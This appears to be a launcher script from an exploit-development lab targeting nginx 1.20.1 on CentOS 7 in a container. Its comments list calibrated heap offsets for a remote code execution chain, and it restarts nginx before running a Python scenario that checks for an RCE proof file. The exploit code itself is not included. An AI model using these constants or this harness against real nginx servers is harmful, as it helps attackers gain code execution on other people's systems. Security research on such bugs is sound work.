#!/bin/bash
# Stage I port: PoolSlip x Rift on the nginx.org EL7 RPM build
# container c7rpm = centos:7 + nginx-1.20.1-1.el7.ngx.x86_64.rpm (glibc 2.17-317.el7)
# calibrated constants: H0_OFF=0xfc030 CMD_HOLDER_OFF=0x27680 when started from /lab (run_v5r.sh);
# 0xfc020/0x27670 when started manually from / (drift 0x10 by start env).
# HOLE=0x1820 V_OFF=0x810 N_PAD=5088 K_ESC=1072 TARGET_OFF=0x2070 unchanged
cd /root/phase10_tx/c7lab
mkdir -p evidence
docker exec c7rpm sh -c 'rm -f /tmp/rce_proof; pkill -x nginx 2>/dev/null; sleep 0.8; cd /lab; (setsid nohup /usr/sbin/nginx -c /lab/nginx_src.conf > /tmp/nginx_src.log 2>&1 < /dev/null &); sleep 1.2'
MODE=${MODE:-complete} CLOSE_V=${CLOSE_V:-0} HOLD=${HOLD:-2} SNAP=${SNAP:-0} LAB_PORT=19323 \
  H0_OFF=${H0_OFF:-0xfc030} CMD_HOLDER_OFF=${CMD_HOLDER_OFF:-0x27680} \
  RUNS_FILE=${RUNS_FILE:-} DUMP_OUT=${DUMP_OUT:-/root/phase10_tx/c7lab/heapdump_v5r.bin} \
  python3 scenario_v5r.py
